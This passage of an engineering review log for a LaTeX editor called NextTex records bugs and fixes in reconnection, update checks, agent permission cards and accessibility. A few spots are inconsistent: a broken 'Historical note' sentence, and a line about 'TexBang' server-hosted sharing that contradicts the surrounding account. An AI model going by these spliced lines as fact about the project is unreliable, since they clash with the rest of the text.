lines later. The tab regularly missed its own build starting.

The same absence is why a lost `compile_done` latched the strip on Compiling
for ever. **A flag raised by one event and lowered only by another needs a way
to be read, not only listened for.** That is the general rule and this is the
particular one: the event stream's first frame, on every connection and every
automatic reconnection, is now `compile_state`, the state of every document's
build. It is authoritative about what is running and says nothing about what a
build produced, so a browser that already has a result keeps it.

Two smaller ones in the same pane. The cancellation check on the PDF fetch was
on the success path and on neither failure path, so a superseded 404 could
draw the "no preview" screen over a page that had already loaded.

### A stopped server is not a moved deployment, and the promise beside it has to be true

Two records that are one story. A pane is a dynamic import, so when a deploy
replaces the built assets under an open tab, the next pane it opens asks for a
chunk that is no longer there. Reloading onto the new build is the only cure
and the boundary does it, once for each version of the server: the tab
remembers the commit it reloaded onto, so a second update while it stays
open reloads it again, and a chunk that fails against that same commit is a
real fault and gets the screen. Until 29 October 2026 the tab remembered only
that it had reloaded, and the second update showed the screen. What decided when was a pattern over the error
message, and the pattern included a bare `Failed to fetch`, which is what a
browser says for **any** request it could not make.

So a NextTex that had simply stopped was read as a deployment that had moved.
The tab reloaded itself onto the browser's own error page, `ERR_CONNECTION_REFUSED`,
and the editor and everything in it that had not reached the server went with
it. The Windows laptop watched that happen four minutes after the app had told
it, in a `title` attribute, that what you type is kept here until it
reconnects.

The two are separable and were always distinguishable. A browser that could
not import a module says which module; a dead server does not. And the
document socket already knows: `connection` is `offline` before any of this.
`worthReloading` asks both questions, and the boundary asks it.

The socket is slow to know, though. It can say `live` for most of a minute
after a network has gone, and from 8 to 17 November 2026 the laptop's
collaborators chip failed to load ten times in that minute, each time with
its network down, and each time the whole window went and the tab reloaded
onto nothing. So before reloading the boundary asks for the chunk itself,
with `probeChunk`, past every cache: a server that answers, even with a 404,
is one a reload reaches, and a request that cannot be made shows "NextTex is
not answering" and stays. **A piece the window can do without fails on its
own.** The collaborators chip, the history banner, the update footer, the
screen guide, the join offer card, the editor's selection verbs, word menu
and comments, the file card and the access card are made with `optional`
in `Boundary.tsx` rather than `lazy`: inside a `Quiet` boundary that records
the error, draws nothing, and tries a fresh import once the connection has
been down and is live again, since `lazy` keeps a failed import's rejection
for good. It also tries on a clock, after five seconds and then doubling to
five minutes, because a laptop that wakes from standby for a few seconds
fails the fetch without the connection ever going down; that left the chip
missing until a reload three times from 20 to 24 November 2026. And a
browser keeps a failed module import too, rejecting the same URL again
without a request, so `freshAfterFailure` in `boundary-cause.ts` makes each
retry import the URL the failure named with a `?retry=N` query of its own.
Until then no retry had ever fetched anything.

Once the tab stays, what it says has to be true as well. The failure screen
explained every failure as an update that had happened while the tab was open,
which is a confident and false account of a server somebody stopped, pointing
at a Reload that cannot work. It says which of the two it is now.

And the promise moves out of the tooltip. "What you type is kept here until it
reconnects" was a `title`: the one place the app said what happens to a
writer's work was a place you had to already suspect something to find, and no
place at all on a tablet or to a screen reader reading the strip. It is beside
the word `offline` now. A promise that is on the screen is one the rest of the
app has to keep, which is the reason to move it and not only the effect.

### A check that never reached the network is not an answer about the code

The largest instance of one number carrying two meanings, and the one with the
worst consequence, because the thing it got wrong is whether the writer is
running the version they think they are.

`check()` returns early when the fetch fails, before `behind` is ever
assigned, so it keeps its dataclass default of zero. The footer reads
`report.behind === 0` and draws **Up to date.** Nothing between that line and
the checkout test looks at `error` or `reason`. There is a card that says the
repository could not be reached, and it belongs to `phase.kind === "error"`,
which is the request itself failing; a report that arrives successfully
carrying an error is not that phase and reached nothing that would draw it.

The Windows laptop found it because its server cannot resolve `github.com`
while a shell on the same machine can. It sat five commits behind, was told it
was current, and could not start an update from the page either, because
`can_update` was false and the route refuses. The documented recovery was the
one path closed.

A count cannot say "I could not ask", so the report says it: `checked` is
false until the fetch has actually happened, and the footer asks that before
it reads any number. The rule is the general one this section keeps arriving
at. **A field that means "how many" must never be the field that also means
"I do not know".**

The refusal from the update route carries git's own words after the reason
now, for the same reason: "there is nothing to update" is a statement about
the code, and a fetch that failed has not earned the right to make one.

### The transcript may say a thing is being asked about, never that it happened

A permission card and the tool call it is about are one event, and the panel
drew them as two rows saying the same command, one above the other. That is
the small half. The large half is that every verb in the table is past tense
and the tool row is written when the call arrives rather than when it is
permitted, so `Ran echo hello` sat above a card headed **Run a shell command**,
and if the writer said no the transcript kept both: `Ran`, then `Denied`, the
same command twice, nothing having run.

`docs/design.md` section 28 gave its worst-finding subsection to the record
inverting fact. This is that, in the place a writer looks first.

The two rows had nothing tying them together, and the tie was in scope the
whole way: the SDK hands `_pre_tool` the tool call's id and `_decide`,
`_by_mode`, `_ask_user` and `_settled` all dropped it. The card carries it now,
as `toolId`, on the wire and in the record, so the pairing survives a reload
rebuilding the panel from the transcript.

With the pairing, two things follow. `tidy` folds an **answered** card into its
call, so the command reads once. An **open** card keeps its own row, because it
is a question with four buttons on it and a question the writer cannot answer
is worse than a repeated line. And the row above knows which of the three
states it is in, so it says **Running** while the card is open, **Ran** once
the call was allowed, and **Did not run** when it was refused.

`verbFor` holds both tenses and a test asserts that every tool whose past
tense is a claim has a present tense, so adding a verb to one table and not
the other cannot quietly reintroduce this for that tool.

### One connection was modelled and the other was not

Three records and one absence. The interface has no representation of the peer
link anywhere in its lifetime: it cannot draw a collaborator arriving, cannot
draw one present, and cannot draw one leaving. All three were the same empty
space in the tab strip, and the one badge that does exist watches a different
connection entirely.

`connection` in `collab.ts` is the state of **this browser's WebSocket to its
own server**, built against `location.host`. The peer link, the iroh leg that
carries a collaborator's edits, is not in it. So a laptop that loses its
internet while its browser still reaches localhost shows nothing at all: no
badge, a live-looking interface, and the other person's edits silently stop
arriving while both of them keep typing. That is the honest answer to what
"not connected" looks like on a real network, and it is why the experiment
that would have produced it was not worth running.

The server had modelled it the whole time. `PeerNetwork.state()` answers
`connected` per member, `GET /projects/{id}/collab` serves it, the share sheet
polls it every four seconds, and `Editor.tsx` made the same call and kept only
`me`. The array went in the bin everywhere else.

Three changes. The store keeps the share, from the call the editor was already
making. A link being adopted or dropped publishes `collab_peers`, so arrival
and departure are transitions rather than whatever the next four-second sample
happens to catch: the writer's typing stops reaching anybody at the instant the
link goes, and a sample is not news. And `Collaborators` gains its third
branch: shared, somebody has joined, none of them connected, drawn as
"Sharing with Bob, not connected".

**Two badges, not one badge with two meanings.** The browser's own socket being
down and the peer link being down are different facts, both can be true at
once, and they are drawn separately. Folding them into one word is how a writer
comes to believe the wrong one, which is the mechanism this whole section is
about.

The laptop's last report is what made this three records rather than two. It
sampled its own screen once a second across the window in which the share it
had joined was shut down from this end, and every sample was identical:
`{offline: null, collaborators: null, caretLabels: [], editor: true}`. A writer
whose only collaborator has permanently gone, whose copy is now an ordinary
folder of files, saw exactly what they saw while the collaboration was live.

### Losing edit access with a document open

A change to viewer locks the editor across open tabs and shows a read-only
notice. The browser cannot tell which individual edits the server received.
It keeps an in-memory copy of each locally edited open file and reconnects
to the shared documents without replaying the old changes. The notice offers
copy and download for each draft. Leaving or refreshing the page discards
these copies. Regaining access enables editing of the current shared text.

### `??` on the page, and the only cure written in a tooltip

A fast build is one pdflatex pass. That is what makes typing feel immediate,
and it is also what cannot resolve a reference or a citation, so the preview
shows `??` where a number should be. Everything about why was somewhere else:
a warning count in the status strip, a pane away from the page showing the
`??`, with `mark_warnings` off by default and the diagnostics drawer never
opening itself. A writer sees `??` and has no way to know it is the build
rather than their document.

The strip says it now, beside the scope it already prints: **Whole document ·
references pending**. `referencesPending` asks both halves of the question,
because a *full* pass that still has an undefined reference means a label
really is missing, which is the writer's problem and a different sentence.

And the cure gets a control. Rebuilding everything was Shift-click on a button
labelled Rebuild, written down in a `title` attribute: undiscoverable, and no
use at all on a tablet. The modifier stays; a **Rebuild everything** press
appears beside it when there is a reason to press it.

### Identity by position, in a list that is rebuilt underneath it

Four records, and the same mistake twice on the two sides of one screen.

**Which error to start from was chosen alphabetically.** `summarise` took
`min` over `(file, line)`, and the drawer sorted with `localeCompare` on the
filename. Both are the alphabet, and both docstrings, plus the README, say
document order. `chapters/one.tex` sorts before `main.tex`; a broken preamble
makes every chapter complain; so the writer was sent to fix a consequence,
under a note explaining that the list below the first error is usually its
own consequence.

The log's order is the document's order, because it is the order the engine
read it in, and `parse` appends as it reads. So the answer was already the
first element and the sort was undoing it. The drawer keeps errors before
warnings and otherwise leaves the list alone.

Two existing tests encoded the old behaviour, and one of them asserted it
outright: of an error in `chapters/02.tex` and one in `chapters/01.tex`, the
summary was required to name the second. That is only right when the
filenames happen to sort into the order the document includes them in, which
is true of numbered chapters and of nothing else. Both were rewritten with
their reasoning, because a test that passes and is wrong is worse than one
that fails.

**Which row was open was an index into that list.** The drawer kept `expanded`
and `selected` as positions in a `useMemo` recomputed from every build. A
build that reordered the list left the expansion and the selection bar on
whichever diagnostics had landed in those two slots: a row the writer never
opened and never chose. They are keyed by the diagnostic now, on the same
document, file, line and message the server's own `Diagnostic.key()` uses.

**A helper file belonged to whichever chapter came first.** `chapter_for`
matched by containing directory, and with flat chapters every helper matched
every chapter equally, so the loop kept the first one. A fast build was scoped
to a chapter the edited file has nothing to do with, the writer's change was
not in the pages that came back, and nothing said why. A tie is not an answer:
it returns not-scoped, which the caller already builds the whole document for.

**And a printed percent sign hid the rest of its line.** Six copies of
`^[^%\n]*` guarded these scans, and `\%` is a percent that prints. "We
recovered 95\% of it. \input{chapters/one}" made the `\input` invisible to the
dependency graph and to the chapter scoping, so a chapter silently stopped
being rebuilt because its parent line had gained a percentage. One
`LINE_START` now, in `deps.py`, imported by `compile.py`, matching either an
ordinary character or a backslash and whatever it escapes.

> Revised. That head was correct and slow: a general group repeated per
> character, backtracking through every line to find the command, and the
> close of the run measured opening a project at 250 ms against the 94 ms the
> README had recorded. It could also match once per line, so the second of two
> `\include` commands on a line was invisible. The patterns are plain scanners
> now and `uncommented` in `deps.py` checks each hit's line prefix for an
> unescaped percent, which costs a short backwards scan per command found
> rather than a backtrack per character of the file. Opening a project measures
> 20 ms, and both commands on a line are found.

### Something written down once, at the moment it was first true

The largest family in the review, and the repository's own: a flag goes up and
the way down is missing, or is on only one of the paths out. Eighteen records,
each small, and the reason to do them together is that the question that finds
them is one question. **Count the ways this can end, and check each one lowers
what it raised.**

**A failure was being stored as an emptiness.** `refreshHistory`,
`refreshTrash` and `refreshGit` each caught their error and set an empty list,
so a panel whose request failed drew its ordinary empty state: no versions of
this file yet, an empty trash, no repository. The last is the worst, because
the git panel's empty state is an offer to set up a backup, put in front of
somebody who may already have one. Three states, not two, and the panels draw
the third.

**One failure anywhere stopped every later push.** The commit-and-push button
ran `act("commit")`, then read `get().error` to decide whether to go on. That
is the store's session-wide error slot, written by about thirty unrelated
places and cleared by none, so any earlier failure in the app silently turned
the button into a commit-only button until the tab was reloaded. `act` returns
whether *this* action worked.

**"Not now" had no later.** The GitHub card's dismissal is written per project
and was read back only to keep the card away, so a writer who set it aside
once had no route to the wizard for the life of that project short of clearing
their browser storage. There is a Back up control in the panel's header now.

**Everything else the git panel holds followed the writer into the next
project.** The effect on `projectId` re-read the dismissal and nothing else, so
a half-written commit message, a pasted access token and a half-finished
wizard all came along.

**A folder name that was refused stayed refused-looking while it was
retyped.** The error under the field cleared on Escape and on success and not
on typing, which the rename box in the file tree already gets right.

**One flag, two writers, one clearer.** Changing the model mid-turn is
deferred. Changing to another model and then changing your mind back to the
one already in use cleared the pending model and left the deferred flag
raised, so when the turn ended the change was applied with nothing pending and
the project fell back to the account's default.

**Spell checking never came back once turned off.** The compartment holding
the checker is per editor state and turning the setting off empties it;
turning it on again asked a module-level ref whether the checker was loaded,
found that it was, and dispatched the settings into a state with no spelling
field. Asked of the state instead. Half of that record was wrong and is
corrected in it: a second tab opened with spelling on *is* checked.

**Two awaits with no catch**, in a file where every other call has one: a
refused purge and a refused version name were unhandled rejections, so nothing
appeared and the writer concluded the versions had gone.

**A confirmation outlived the thing it was confirming.** Pressing Restore on a
version and then clicking a different one left "Replace the file with this?"
on screen, now asking about a version nobody had asked about. The banner is
keyed by the version.

**Reading a second version broke the live buffer.** `viewVersion` parks what
the editor is showing so "Back to now" can restore it, and a second version
parked the read-only state of the first. The writer was returned to a pane
that looked live, was not editable, and swallowed what they typed.

**A cached rejection.** One failed fetch of the maths renderer was kept for the
session, so every equation after it hovered as nothing.

**Leaving a project left it open.** `closeCollab` was exported and called from
nowhere, so going back to the projects screen kept every document socket and
showed the previous project's collaborators beside the next one's.

**And the verb row followed you to another file**, offering to rewrite a
paragraph that is no longer selected or even open.

**The caret readout followed you too**, and was fixed after the run closed.
Swapping to another file replaces the editor's state without a transaction,
so the update listener that writes the line and column to the strip was never
told, and "Ln 106" sat over an empty new file until the first keystroke. The
run's own attempt left the readout stuck after the swap and was set aside as
half understood. The reading now is taken from the state on screen, after the
swap, and written straight to the store rather than through the listener's
path, which also places the verb row, tells collaborators where this browser
is and arms the focus timer, none of which a swap should do.

### The join card says nothing has been written, and now that is true

Four statements in this repository said that accepting an invite writes
nothing until the writer says yes: the card itself, the comment above the
pending join, the docstring on the client wrapper, and `docs/architecture.md`.
None of them was true. The join called `store.flush()`, which writes every
document, and then `store.close()`, which flushes again, so by the time the
card was drawn the folder held the whole project.

The Windows laptop proved it with timestamps rather than by reading the code.
With the card still on screen its folder held `main.tex` complete and readable
from preamble to `\end{document}`, and `nexttex.toml` and `references.bib`
carrying an mtime a full minute older than the card. So Discard had to delete
real files rather than decline to create them, which is the opposite of what
the writer was promised, and a server killed in that window left a stranger's
project in a folder nothing knew about.

The store and its connection stay open until the answer now, and
`PendingJoin.release` closes them either way. Nothing reaches the disk before
Accept.

**The manifest is not the project.** The wait that decides a join has arrived
looked for any text record, and `send_documents` pipelines the bodies behind
the manifest without waiting for a reply, so that was true well before the
text was. It slept half a second for luck and wrote whatever had not landed as
an empty file. It waits for the bodies now, and says so plainly when only part
of a project arrives rather than writing the half that came.

**A file was offered and never arrived.** `figures/.gitkeep` has no suffix, and
the tree classified by suffix alone, so it was binary; blob transfer carries
history blobs by content address and never file bodies, so nothing behind the
manifest record ever travelled. The card counted four files and three landed,
and the one that went missing was the one whose whole job is to carry an empty
directory. The interface had always had the right rule, in `file-kinds.ts`, and
this side said the opposite: `Path(".gitignore").suffix` is empty, so even the
entry for `.gitignore` in the suffix list never matched. `kind_of` is one
function now and an extensionless name is text.

**And an empty document was never written even when it was carried.** `_dirty`
is filled by the observer on a document that changed, and a document that
arrives with nothing in it produces no change to observe, so accepting wrote
every file except the empty ones. `project_everything` marks the lot.

**None of the three sizes on the card matched what landed.** `size` is written
once, when the sharer first adopts a file, and never refreshed as the document
is edited, so the card was quoting a number from whenever the project was
first shared: 3 kB for a file that arrived at 957 bytes. It is measured from
the body that actually arrived. It is still the sender's line endings, which
is a real difference on Windows and is said on the card rather than fixed,
because the joiner's own newlines are the right thing to write.

### Everything the writer never sees is unbounded, and the loop pays for it

NextTex is one process with one event loop. Every autosave, every event stream
and every collaborator's socket goes through it, so anything synchronous in a
route is not slow for the person who asked: it is slow for everybody who
happens to be writing at the time. That is why none of these was ever
reported. They are all on the path of something nobody can see.

**The write route had no ceiling at all.** `text: str`, written atomically
with two fsyncs, hashed, compressed into a version and scanned three times,
every step on the loop. Forty megabytes measured at 1.61 seconds during which
nothing else on the install was answered, against a nine to eleven millisecond
baseline, and the file it produced could not then be opened, because the read
route refuses anything over ten megabytes. The same ceiling now applies at
both ends, and the write, the version and the edit note are threaded.
`_ingest` is not, because it folds into a pycrdt document.

**Uploading a paper ran two subprocesses inline.** One second of held loop for
one ordinary PDF, in a file where everything comparable was already threaded.

**Emptying the trash was an unbounded `rmtree` and a ledger walk on the loop.**

**And three things could be asked for from outside.** A frame header was
allowed to be sixty-four megabytes of JSON parsed on the loop before anything
had looked at what kind of frame it was; the transport's read had no timeout,
so a peer that declares a length and never sends the bytes held its buffer for
ever; and hashing a new password held the loop for the fifteen milliseconds
that hashing is deliberately expensive for.

Two are in the backlog rather than fixed, both with their measurement. Building
a session walks the project on the loop, and the fix is forbidden: a session
builds its pycrdt documents and those belong to the thread that built them. A
collaborator's settled edit records its version from inside the flush, and the
whole path benches at 3.39 ms against a 120 ms budget.

### What a request that goes wrong is told

Three answers a browser could not read.

A GET was exempt from the origin check before anything looked at the headers,
and `SameSite=Lax` does not separate ports, so a page on another port of
localhost is same-site with this one and its cookie travels: that page could
read a project's file list, its transcript, its papers and its settings, one
request at a time. `Sec-Fetch-Site` is read for every method now. A request
that sends no such header is still allowed, because that is curl, the
installer and the printed link, and a page cannot forge an absence.

The single-page catch-all is registered last and claimed everything no route
wanted, which is right for the app and wrong for the API: a typo in a path
answered 200 with the whole interface as its body, and the browser's error
path read that as success and tried to parse a page of HTML.

And a body FastAPI would not accept came back as a list of objects under
`detail`, which the one error path in `api.ts` renders as "[object Object]"
for what is nearly always a missing field.

Two more that are about telling the truth rather than about shape. Filing a
conversation away cleared the in-memory record before the rename that might
fail, so a rename that failed emptied the panel, reported success, and
appended the next thing said to the end of the old file. And the file watcher
retried in complete silence for the life of the process, so a project whose
watch could not start looked exactly like a project where nothing outside the
app ever changes.

### Three tools that leave this machine, and one that runs anything

The fence has three positions and the middle one is the interesting one. It
says: the work runs without asking, and two things still stop it, a write
outside the project and anything reaching the internet. Two of the tools it
was letting through were neither of those in name and both of them in fact.

Running a Python script the model wrote is more than any single shell command
could be, and it was fenced for that reason at the first position and silent
at the middle one, because the list of answers that hold a tool back named
four cases and the code that read the list named three. Searching the
literature, adding a reference by DOI and checking a bibliography against its
publishers all reach out over the network with terms taken from files that may
not be the writer's, and they went through without a card because they are the
app's own tools and the app's own tools were waved past as a class. The
README's page on what leaves this machine already listed all three, so the
promise was written down and not kept.

Each now has a card of its own that says what the query is and where it goes.
At the last position, where the writer has said to ask about nothing, they stay
silent, as everything does.

### Two sentences that agree read as a form letter

A permission card has a headline, the thing itself, and then up to two
sentences. They answer different questions. `consequence` says what will
happen if this is allowed. `reason` says why this app is stopping at a setting
where the writer asked it not to. On a network card at the middle position both
were answering the second one, in nearly the same words: "what it sends is
chosen from what the project's files say", above "what is sent and where it
goes are chosen from files that may not be yours". Two sentences that agree are
read as boilerplate and boilerplate is scrolled past, which is the opposite of
what a card asking for a decision needs. The reason wins there, because it is
the one answering the question the writer is actually asking, which is why this
stopped when they had said not to stop.

Beside it, the same card was drawing the rule it would remember in the
protocol's own vocabulary: `Bash:latexmk`, `write:/home/writer/papers/main.tex`.
That is a wire format, and the colon is doing work that only reads as work if
you already know the grammar. It says "shell commands starting with latexmk"
and "changing …/papers/main.tex" now. The whole rule is still in the row's
tooltip for anybody who wants it.

And of the two answers that remember something, only one would say what. "Allow
always" had a line that appeared on hover naming the rule; "For this
conversation", sitting right beside it and remembering the same rule for a
shorter time, had nothing. The difference between the two is the entire reason
there are two of them, so it is exactly what the line has to draw: the same
line now says "Remembers:" for one and "Until this conversation is cleared:"
for the other.

### A card that expired is not a card that was refused

A card left unanswered times out, and the turn goes on without the tool. What
the panel drew, and what the transcript wrote down, was "Denied". That is a
statement about a decision, and nobody made one. It matters most on the
transcript, which exists to be read months later as the account of what was
done to somebody's document: refused says the writer looked at this and said
no.

The timeout now announces itself, the card reads "Not answered", and the record
carries `expired` as a third decision beside allowed and refused. Answering a
card that has already expired is told so rather than silently doing nothing,
because from the writer's side those two look identical.

### One question, typed once, in every window

A question typed in one tab appeared only in that tab, because the bubble was
pushed by the composer that sent it rather than by the event that says a turn
started. Every other window learned a turn was running and had nothing to say
was running. Moving the bubble to the event alone would have made the writer's
own question appear a beat after they pressed Send, on a slow machine visibly
so, which is worse. So the composer still draws it immediately, marked
pending, and the event either adopts that bubble or pushes one of its own. The
tab that asked sees no delay and the others see the question.

### A turn that stops has to say so, whoever stopped it

Everything the panel does after a question is keyed on one event arriving, and
`interrupt` was the only path that reliably sent it. A turn cancelled any other
way, by the session reaper on eviction or by a shutdown, ended in silence: the
turn was over and the panel still said it was thinking, with a Stop button that
by then really was the no-op it is never allowed to be. Both remaining agents
say it now, exactly once however the turn ended, and the parity test cancels a
turn from outside to check.

Two smaller repairs to the same record. A tool row for the range rewrite said
"Rewrote what you selected", which is a claim about the writer: the tool takes
a line range and the model chooses it, so the row now says "Rewrote lines" and
names them. And an approval given silently by the middle position was writing
"Asked at this setting" into the audit trail as its reason, which is a sentence
about a card that was never put up.

### A hundred pixels of nothing beside a clipped sentence

The agent panel's header has one line saying what the agent is doing this
second, and a spacer whose only job is to push Stop to the right edge. Both
were flexible, so the browser split the free space between them evenly: the
line clipped at half the room it could have had, with the spacer sitting beside
it holding a hundred pixels of nothing. On a panel three hundred and twenty
pixels wide that is the difference between reading `Read chapters/02_theory.tex`
and reading `Read chapte…`. The spacer is only drawn when there is no activity
line, which is the only time anything needs pushing.

### Three commits, and the interface reporting the middle one

An install can be at three different places at once. The commit the running
process loaded, the commit the files on disk are at, and the commit the remote
is at. A Windows laptop was found holding exactly that: `b7b60f2` serving,
`96d2b46` on disk, `b6a300d` upstream, having fast-forwarded overnight without
restarting.

What the interface reported was the middle one, everywhere, because the
instance route answered `head` by running `git rev-parse HEAD` when it was
asked, and that reads the working tree. The footer then compared that same disk
commit against the remote and said the install was up to date. Everything the
writer could see agreed, and all of it was about a copy of the code that was
not running.

They are two fields now. `head` is read once, when the process starts, and
cannot move while it runs. `diskHead` is what the files say now. When they
differ the footer says so before it says anything about GitHub, because "up to
date" is true of the files and false of the program reading them, and it is the
program the writer is using.

### An update that did three of its four steps and said it was fine

`update.ps1`'s own synopsis promises pull, reinstall, rebuild, restart. Its
restart looked for a scheduled task, found none, printed "not running as a
scheduled task; restart it yourself", and exited zero. Registering a scheduled
task needs administrator and this installer is deliberately not run elevated,
so an ordinary Windows account gets a Startup-folder shortcut instead, which
means that branch is what most installs take. Every caller, including the
update footer watching from the page, read a half-finished update as a
finished one.

The same decision caused two more. Dependencies were being updated underneath
a running server, so pip could not delete the compiled extension the server had
mapped and left a `~ycrdt` directory behind in site-packages, one per update,
for the life of the install. And there was no log: the operation most likely to
leave a machine in a state its owner cannot explain wrote nothing to disk, while
the install beside it has written `install.log` from the beginning.

So the script stops the server before it touches the dependencies and starts it
again afterwards, on either install shape: the scheduled task if there is one,
the Startup shortcut if there is not, since the shortcut's target is what the
installer decided and launching it starts the server exactly the way logging in
would. When neither can be done it says which two things it looked for, gives
the command to run, names the log, and exits one. It sweeps up whatever earlier
updates left behind while nothing has those files open, and it writes
`update.log` beside `install.log` on both platforms.

Three more came from running it on that laptop for real, and the first is
the one worth remembering. The dependencies step wedged: pip sat for fifteen
minutes with no CPU, no sockets and no temporary directory, and the server was
already stopped, so the machine had no NextTex for that quarter of an hour. The
operator killed pip by hand, and the step printed "up to date" and the script
exited zero. Nothing had ever read `$LASTEXITCODE`, so a killed install and a
finished one were the same thing to it, which is the fault the restart branch
had just been rewritten to remove, one step to the left.

And the log was keeping the wrong half of the run. `Start-Transcript` records
what PowerShell writes and not what a program writes, so git, both pips and the
interface fetch each appeared in `update.log` as a single glyph: the console
said "Already up to date." and "interface downloaded" and the log, whose entire
purpose is diagnosing an update on a machine you cannot see, recorded neither.
Every program now runs through one wrapper that pipes its output through
`Write-Host`, which the transcript does keep, and that reads its exit code and
stops the run when it is not zero.

The third was the reason that machine's update check could not reach GitHub.
`gitrepo._environment()` builds git's environment from nothing, deliberately,
so that a writer's own git configuration cannot change what this app does, and
it passed five names. On Windows the socket stack will not initialise without
`SystemRoot`, so every lookup failed as "Could not resolve host" while a shell
on the same machine over the same URL worked perfectly. It was proved by
varying one name at a time against that builder: with `SystemRoot` the lookup
succeeds, with `SystemDrive` instead it fails. The docstring said the names
listed were "the ones that being absent actually breaks", which was true on
POSIX and needed a fifth.

Which process to stop is not the question it looks like. The shortcut runs
`.venv\Scripts\python.exe -u server\run.py`, and on an install whose
interpreter came from the Microsoft Store that process immediately re-execs
into the Store Python, so what holds the port is a child with a different
image and a different process id from the one the shortcut started. Stopping
by image name would stop the launcher, leave the child serving, and the start
afterwards would fail on the port being in use, which is the single line that
filled that laptop's `server.err.log` in September. Whoever owns the listening
socket is the server, by definition, and the port comes from the install's own
`config.json`, because a named instance derives its own from its name. The
waits are on the port rather than on the process for the same reason: started
is not serving.

### A flag that was accepted, documented, and ignored

Historical note: early shell installers read a directory override flag before
branching between local checkout and remote clone modes.
installer from inside a checkout and asked for the install to go elsewhere got
their working copy reinstalled instead, its `.venv` brought up to date and its
`frontend/dist` replaced, with one line of banner reading "installing the
checkout at ..." that scans as a statement rather than as a correction.

Refused rather than honoured. The design is right: run from inside a checkout,
this installs that checkout. What was missing was saying so when the answer
disagrees with the question. Asking for the checkout it is standing in is still
fine, because that answer is redundant rather than wrong, and a script that
refuses a correct answer is worse than one that ignores it.

### Half the contrast, in the theme most people use

`--line`, `--pen-wash` and `--hint-wash` are mixtures: `color-mix` over
`--ink-3`, over `--pen`, over `--hint`. They were declared once, on bare
`:root`. A custom property whose value contains `var()` is substituted where
it is declared rather than where it is used, so all three computed against
the light palette's ink and were then inherited, already resolved, into the
block that gives the app's furniture the dark palette inside a light theme.

Every border, separator and drag handle in that furniture was therefore drawn
from the light ink on dark surfaces. The status strip's top border measured
1.44:1 against the 2.56:1 the same border has in a whole-dark theme, on the
identical background; the composer's separator, 1.32 against 2.34. Half the
contrast, in the theme the app opens in.

`.nx-theme-white` below already redeclares `--line` for exactly this reason,
with a note explaining the arithmetic. That it was needed there and not done
here is the whole finding, so the guard is structural rather than numeric:
every block that moves an ingredient has to move what is mixed from it, and
`contrast.test.ts` now walks the stylesheet and says so. It cannot measure
`color-mix` without a browser, and it does not need to.

### Five surfaces the accessibility sweep had never opened

The reason `nested-interactive` survived is in the sweep rather than in the
code. `a11y.spec.ts` visited the screens that are on arrival, and every one of
the surfaces the fault lived on needs a step first: an error to open the
drawer, a row's menu to reach history, a turn in flight to draw the agent
panel's working line. A sweep of what is already on screen is a sweep of the
easy half.

Opening all five changed the count in both directions. The fault, impact
serious, is on the diagnostics drawer and the history panel, and on the papers
panel, which nobody had listed. It is not on the download menu, which is a real
button opening a `role="menu"` of real buttons and has never been anything
else, and it is not on the agent panel as that panel stands now. One shape underneath the three that have it: an element carrying
`role="button"` with a real `<button>` inside it, so assistive technology is
told the outer element is one button and the inner control is either
unreachable or folded into that button's name.

The diagnostics row is a plain div with a real button over the part that says
what the error is and Fix beside it. The history row is the same shape, with
the version's own action stretched across the row and the naming control and
the menu layered above it. The papers panel's Stop was a `role="button"` span
inside the header button and is now a button beside it. The file tree needed
nothing, which is worth recording: a treeitem is not a role whose children are
presentational, so the button inside it was never the fault, and restructuring
it introduced `aria-required-children`, impact critical, before the sweep
caught that too.

### A control that cannot be used says so

The status strip's dot and label are a button, and in four of its seven states
it opens nothing. It was focusable in all seven, so somebody tabbing through
the editor stopped on it, pressed it, and got no answer and no reason. It is
disabled in those four now, which also means the accessibility sweep has to
earn its error before it can open the drawer.

### A menu only a mouse could open, walk or close

The spelling menu claimed `role="menu"`. A keyboard user met nothing at all.
Focus never entered it, so an arrow key moved the caret in the document behind
the backdrop while the menu stayed put over a page that was now scrolling
underneath it. Escape did nothing, because the dismissal was a pointer-only
backdrop. And it could not be opened from the keyboard in the first place.

That last part had a specific cause worth writing down. Shift-F10 and the Menu
key do reach the page, as a `contextmenu` event with no pointer behind it, and
Chromium reports its coordinates as 0, 0. Read literally that is the top left
corner of the window, so the menu opened at a negative offset inside the pane
and was drawn off screen: from the writing chair, the key did nothing at all.
A `contextmenu` with no coordinates is now anchored to the misspelled word the
caret is in, which is what the key means; Mod-. does the same, because
Shift-F10 is not on every keyboard and the Menu key is missing from most
laptops. Focus moves into the menu when it opens, the arrows and Home and End
walk it, and Escape closes it and gives the editor the caret back.

### Two roving tab stops that could name a row that is not there

The file tree is one tab stop and the arrow keys move inside it, which is the
right shape: forty files should not be forty tab presses. Which row carries it
was `focusPath ?? activePath ?? first`, and `focusPath` was written in four
places and cleared in none. The moment it named a path that no longer exists,
deleted, or renamed, since committing a rename rebuilds the tree without
touching it, the expression matched no row and **the tree had no tab stop at
all**. It could not be reached with Tab again until somebody clicked a row with
the mouse, which is the one thing the person this affects cannot do.

The candidates are tried in order against the rows actually on screen now, and
the first one present wins, so a stale preference is a preference that is
ignored rather than a rail that cannot be reached. The Sections panel below it
had the same fault with an index instead of a path: a heading number from a
long chapter left a three-heading file with no row carrying the stop. It is
clamped, and reset when the file changes.

### Two answers, and the destructive one was the emphasised one

The confirmation that ends a conversation drew `Start new` as the
ghost-button at `--ink` and `Keep this one` as `quiet` at `--ink-3`, which is
the ink section 19 gives to `\include` rows that cannot be chosen. So the app
drew the answer it recommends in the colour it uses for things you cannot
pick. They are swapped, and the safe one takes focus, because the default
answer to "shall I throw this away" is no.

Two smaller inconsistencies between neighbours, from the same sweep. The
permission popover marked the current position with a fill alone while the
model popover, one icon along the same strip, marks its selection with a
four-pixel dot as well; it has the dot now. And the Files header carries a
count, as the Sections header one row down always has: two panels in one stack
with the same header shape, one saying how much it is hiding and the other
saying nothing, is a difference a reader has to notice and then explain.

### The error drawer is fetched when something opens it

The drawer draws nothing until it has a height, and a session where every build
is clean never opens it. It joins the tutorial, the PDF pane, the share sheet
and the version panel in being fetched on the click that wants it, which is
what kept the entry chunk inside its budget while this run's fixes went in: 800
kilobytes is the budget, the fixes took it to 800.4, and moving the drawer out
brought it back to 796.

Revised, since the projects rail run: the join offer card, the list of
what a peer is offering before any of it is written, is fetched the same
way, on the join that answers. It is on screen only between that answer
and the writer's decision, nobody reaches it from a cold start, and its
2.8 kilobytes were the headroom the rail needed under the same budget.
The legacy P2P join-offer card was retired when TexBang moved to server-hosted lab sharing (`frontend/src/lab/LabShareSheet.tsx`).

### A drag handle the editor was painting over

Dragging the file rail's divider resized nothing and selected text in the
editor instead. Two sweep shots that should have differed did not: the rail sat
